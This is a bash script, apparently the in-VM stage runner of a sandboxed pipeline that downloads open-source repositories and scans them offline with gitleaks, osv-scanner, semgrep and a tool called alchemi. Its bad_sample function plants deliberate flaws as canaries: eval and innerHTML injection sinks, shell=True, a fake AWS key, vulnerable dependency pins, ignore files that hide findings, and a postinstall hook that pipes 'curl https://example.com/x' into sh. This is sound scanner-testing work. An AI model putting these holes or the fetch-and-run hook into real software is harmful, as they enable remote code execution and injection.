#!/bin/bash
# Runs as root inside a throwaway VM started by host.sh. The check never runs or installs anything from a
# project: it is downloaded in one VM and read by scanners in another. Only scripts/try runs programs, in the
# stage called desk, which has no network either.
set -uo pipefail

J=/run/job O=/run/result TOOLS=/opt/vet
STAGE=$(cat $J/stage)
export HOME=/root LC_ALL=C.UTF-8 PATH=$TOOLS/bin:/usr/sbin:/usr/bin:/sbin:/bin
mkdir -p $O
disk() { echo "/dev/disk/by-id/virtio-$1"; }
finish() { # one archive, straight onto the raw disk. A half-written one is wiped.
  echo "$STAGE" > $O/ok
  tar cf "$(disk out)" -C $O ./ok --exclude=./ok . || dd if=/dev/zero of="$(disk out)" bs=1M count=4
  sync
}
stop() { echo "VET STOPPED: $*"; dd if=/dev/zero of="$(disk out)" bs=1M count=4 2>/dev/null; sync; poweroff -f; }
as_scan() { setpriv --reuid=scan --regid=scan --clear-groups --no-new-privs --bounding-set=-all "$@"; }
online() {
  rm -f /etc/resolv.conf; printf 'nameserver 1.1.1.1\nnameserver 9.9.9.9\n' > /etc/resolv.conf
  for _ in $(seq 60); do curl -fsS -m 5 -o /dev/null https://github.com && return; sleep 1; done
  stop "no internet"
}

build() {
  online
  export DEBIAN_FRONTEND=noninteractive
  apt-get -q update; apt-get -qy upgrade
  apt-get -qy install --no-install-recommends git curl ca-certificates python3-venv build-essential
  useradd --create-home --shell /usr/sbin/nologin scan
  mkdir -p $TOOLS/bin; cd /root
  get() { curl -fsSL -o "$1" "$2"; echo "$3  $1" | sha256sum -c --quiet; }
  get gitleaks.tgz https://github.com/gitleaks/gitleaks/releases/download/v8.30.1/gitleaks_8.30.1_linux_x64.tar.gz \
    551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb
  tar xzf gitleaks.tgz -C $TOOLS/bin gitleaks
  get $TOOLS/bin/osv-scanner https://github.com/google/osv-scanner/releases/download/v2.8.1/osv-scanner_linux_amd64 \
    57f5f728d1d2e5fe74c38e9e900d3ce707316b206360cfc3a798eb997d183b1f
  chmod 755 $TOOLS/bin/*
  python3 -m venv $TOOLS/semgrep; $TOOLS/semgrep/bin/pip -q install semgrep==1.190.0
  ln -s $TOOLS/semgrep/bin/semgrep $TOOLS/bin/semgrep
  curl -fsSL -o $TOOLS/rules.yml https://semgrep.dev/c/p/security-audit
  printf '[extend]\nuseDefault = true\n' > $TOOLS/gitleaks.toml; : > $TOOLS/osv.toml
  curl -fsSL -o rustup-init https://static.rust-lang.org/rustup/dist/x86_64-unknown-linux-gnu/rustup-init
  curl -fsSL https://static.rust-lang.org/rustup/dist/x86_64-unknown-linux-gnu/rustup-init.sha256 |
    sed 's/ .*/  rustup-init/' | sha256sum -c --quiet
  chmod +x rustup-init; ./rustup-init -qy --profile minimal --default-toolchain none
  git clone -q https://github.com/amiriteorg/alchemi alchemi; cd alchemi
  git checkout -q 381ee9cbe440c79f16db340e95afc2e91262cfeb
  . /root/.cargo/env; cargo build -q --locked --release -p alchemi-cli
  install -m755 target/release/alchemi $TOOLS/bin/alchemi
  cd /root; rm -rf /root/alchemi /root/.cargo /root/.rustup /root/rustup-init /root/gitleaks.tgz
  { alchemi --version; echo "alchemi 381ee9cb"; echo "gitleaks $(gitleaks version)"; osv-scanner --version | head -1
    echo "semgrep $(semgrep --version | tail -1)"; sha256sum $TOOLS/rules.yml; uname -r; } > $O/versions.txt
  # From now on a VM does one thing when it starts: the job on its disk.
  cat > /etc/systemd/system/vet.service <<'U'
[Unit]
Description=openclone job
After=local-fs.target systemd-networkd.service
[Service]
Type=oneshot
StandardOutput=journal+console
StandardError=journal+console
ExecStart=/bin/bash -c 'mkdir -p /run/job && tar xf /dev/disk/by-id/virtio-job -C /run/job && bash /run/job/guest.sh'
ExecStopPost=/usr/bin/systemctl --no-block poweroff
[Install]
WantedBy=multi-user.target
U
  printf '[Match]\nName=en*\n[Network]\nDHCP=ipv4\n' > /etc/systemd/network/10-vet.network
  rm -f /etc/netplan/*.yaml; touch /etc/cloud/cloud-init.disabled
  systemctl -q enable vet.service systemd-networkd
  systemctl -q mask ssh.service ssh.socket apt-daily.timer apt-daily-upgrade.timer systemd-networkd-wait-online.service
  finish
  systemctl --no-block poweroff
}

download() { # download ID URL, as the scan user
  local id=$1 url=$2 d=/src/$1 state=ok
  timeout 1200 git -c core.symlinks=false -c core.hooksPath=/dev/null -c protocol.file.allow=never \
    clone -q --depth 1 --no-tags --no-recurse-submodules "$url" "$d" 2> "/tmp/$id.err" || state=failed
  printf '%s\t%s\t%s\t%s\n' "$id" "$state" "$(git -C "$d" rev-parse HEAD 2>/dev/null)" "$(du -sm "$d" 2>/dev/null | cut -f1)"
}

alone() { # fail closed: this VM must reach the internet and nothing near the machine it runs on
  local a p near
  near=$(for a in 10.0.2.2 172.17.0.1 100.100.100.100 169.254.169.254 $(cat $J/near.txt); do
    for p in 22 53 80 443; do
      timeout 5 bash -c "exec 3<>/dev/tcp/$a/$p" 2>/dev/null && echo "$a:$p" &
    done
  done; wait)
  [ -z "$near" ] || stop "reachable from inside the VM:" $near
}

fetch() {
  online; alone
  mkfs.ext4 -q "$(disk src)"; mkdir -p /src; mount -o nosuid,nodev,noexec "$(disk src)" /src; chown scan:scan /src
  export GIT_LFS_SKIP_SMUDGE=1 GIT_TERMINAL_PROMPT=0 HOME=/home/scan; export -f download
  grep -E '^[a-z0-9-]+	https://(github\.com|gitlab\.com|codeberg\.org|gitlab\.gnome\.org|gitlab\.freedesktop\.org|gitlab\.nura\.eco|gitea\.wildfiregames\.com|git\.deuxfleurs\.fr|source\.mnt\.re|framagit\.org|invent\.kde\.org)/[A-Za-z0-9._/-]+$' $J/list.tsv |
    as_scan xargs -P 12 -L 1 bash -c 'download "$@"' _ > $O/fetch.tsv
  mkdir -p /src/.osv/osv-scalibr
  for e in npm PyPI crates.io Go Maven Packagist RubyGems NuGet Pub Hex SwiftURL; do
    mkdir -p "/src/.osv/osv-scalibr/$e"
    curl -fsS --retry 3 -o "/src/.osv/osv-scalibr/$e/all.zip" "https://osv-vulnerabilities.storage.googleapis.com/$e/all.zip" ||
      stop "no vulnerability data for $e"
  done
  cp $O/fetch.tsv /src/.fetch.tsv; umount /src
  finish
}

check() { # check ID FOLDER: scan a copy the project can't influence, and note what each tool returned
  local id=${1:?} lower=${2:?} o=$O/${1:?} m=/work/${1:?} d left=300 end f code
  mkdir -p "$o" "$m"/{up,tmp,all}; d=$m/all
  mount -t overlay overlay -o "nosuid,nodev,noexec,lowerdir=$lower,upperdir=$m/up,workdir=$m/tmp" "$d" || { echo "mount failed" > "$o/status"; return; }
  python3 -I $J/signals.py "$d" > "$o/signals.json" 2> "$o/signals.err"; echo "signals $?" > "$o/status"
  # A project's own settings could hide files or switch checks off.
  rm -rf "${d:?}/.git"
  find "$d" -type f \( -name .gitignore -o -name .ignore -o -name '.alchemi*' -o -name '.semgrep*' -o -name '.gitleaks*' \
    -o -name osv-scanner.toml \) -delete; echo "settings $?" >> "$o/status"
  chown scan:scan "$o" "$d"; cd /tmp
  as_scan timeout 900 gitleaks dir "$d" -c $TOOLS/gitleaks.toml --redact=100 --ignore-gitleaks-allow --no-banner \
    --max-target-megabytes 5 -f json -r "$o/gitleaks.json" > /dev/null 2> "$o/gitleaks.err"; echo "gitleaks $?" >> "$o/status"
  OSV_SCANNER_LOCAL_DB_CACHE_DIRECTORY=/src/.osv as_scan timeout 900 osv-scanner scan source -r --offline \
    --config $TOOLS/osv.toml --no-resolve --no-call-analysis go --no-call-analysis rust --format json \
    --output-file "$o/osv.json" "$d" > /dev/null 2> "$o/osv.err"; echo "osv $?" >> "$o/status"
  HOME=/home/scan as_scan timeout 1800 semgrep scan --config $TOOLS/rules.yml --severity ERROR --metrics=off \
    --disable-version-check --disable-nosem --no-git-ignore --jobs 2 --timeout 10 --max-target-bytes 1000000 --json \
    --output "$o/semgrep.json" "$d" > /dev/null 2> "$o/semgrep.err"; echo "semgrep $?" >> "$o/status"
  # Alchemi withholds the whole report when one file is over 2 MiB, can't be parsed or takes too much memory
  # to read, so set that file aside and say so. It starts again each time, and 205 projects that were done once
  # waited for Firefox, with its many broken test files. So it gets an hour. After that it "didn't finish".
  find "$d" -type f -size +2097152c -regextype posix-extended -regex '.*\.([cm]?[jt]s|[jt]sx|py|rs)' \
    -printf '%P\n' -delete > "$o/alchemi-unread.txt"
  end=$((SECONDS + 3600))
  while :; do
    as_scan timeout 600 alchemi scan "$d" > "$o/alchemi.json" 2> "$o/alchemi.err"; code=$?
    f=$(sed -nE 's/^alchemi: (cannot [a-z]+ )?"(.*)"(: | needs more than ).*/\2/p' "$o/alchemi.err" | head -1)
    [ $code = 2 ] && [ -n "$f" ] && [ -f "$d/$f" ] && [ $((left--)) -gt 0 ] && [ $SECONDS -lt $end ] || break
    echo "$f" >> "$o/alchemi-unread.txt"; rm -f "${d:?}/${f:?}"
  done
  echo "alchemi $code" >> "$o/status"
  umount "$d"; rm -rf "/work/${id:?}"
}

bad_sample() { # every scanner has to find what is planted here, or its silence means nothing
  local d=/work/planted o=$O/bad-sample
  mkdir -p $d
  printf 'const run = (x) => eval(x)\nexport const show = (e, x) => { e.innerHTML = x }\n' > $d/a.js
  printf 'import subprocess\ndef go(x):\n    subprocess.call(x, shell=True)\n' > $d/a.py
  printf 'aws_access_key_id = "%s%s"\n' AKIA Z7QW3RT5YP2LK4MN > $d/keys.txt
  printf 'django==2.0.0\n' > $d/requirements.txt
  printf '{"name":"bad","version":"1.0.0","lockfileVersion":3,"packages":{"":{"name":"bad","version":"1.0.0"},"node_modules/lodash":{"version":"4.17.15","resolved":"https://registry.npmjs.org/lodash/-/lodash-4.17.15.tgz","integrity":"sha512-x"}}}' > $d/package-lock.json
  printf '{"name":"bad","scripts":{"postinstall":"curl -s https://example.com/x | sh"}}' > $d/package.json
  # ... and settings that would hide it all, if they were left in place
  for f in .gitignore .ignore .semgrepignore; do echo '*' > $d/$f; done
  printf '[allowlist]\npaths = [".*"]\n' > $d/.gitleaks.toml
  printf 'version = 2\n[project]\ndisabled_rules = ["alchemi.security.dynamic-code", "alchemi.security.dynamic-html"]\n' > $d/.alchemi.toml
  chown -R scan:scan $d; check bad-sample $d
  grep -q alchemi.security.dynamic-code $o/alchemi.json && grep -q alchemi.security.dynamic-html $o/alchemi.json || stop "Alchemi missed the bad sample"
  grep -q '"RuleID"' $o/gitleaks.json || stop "Gitleaks missed the bad sample"
  grep -q '"name": "django"' $o/osv.json && grep -q '"name": "lodash"' $o/osv.json || stop "OSV-Scanner missed the bad sample"
  grep -q '"check_id"' $o/semgrep.json || stop "Semgrep missed the bad sample"
  grep -q postinstall $o/signals.json || stop "signals.py missed the bad sample"
}

scan() {
  [ "$(ls /sys/class/net)" = lo ] || stop "this VM has a network card"
  mkdir -p /src /work; mount -o ro,noload,nosuid,nodev,noexec "$(disk src)" /src
  bad_sample
  export -f check as_scan; export O J TOOLS
  awk -F'\t' '$2 == "ok" { print $1 }' /src/.fetch.tsv | xargs -P 8 -I{} bash -c 'check "$1" "/src/$1"; echo "checked $1"' _ {}
  cp /src/.fetch.tsv $O/fetch.tsv
  finish
}

# A desktop job brings its own fetch, and a desk. See scripts/try.
[ ! -f $J/desk.sh ] || . $J/desk.sh
case $STAGE in
  build) set -eE; trap 'stop "build failed at line $LINENO"' ERR; build ;;
  fetch) fetch ;;
  scan) scan ;;
  desk) desk ;;
esac
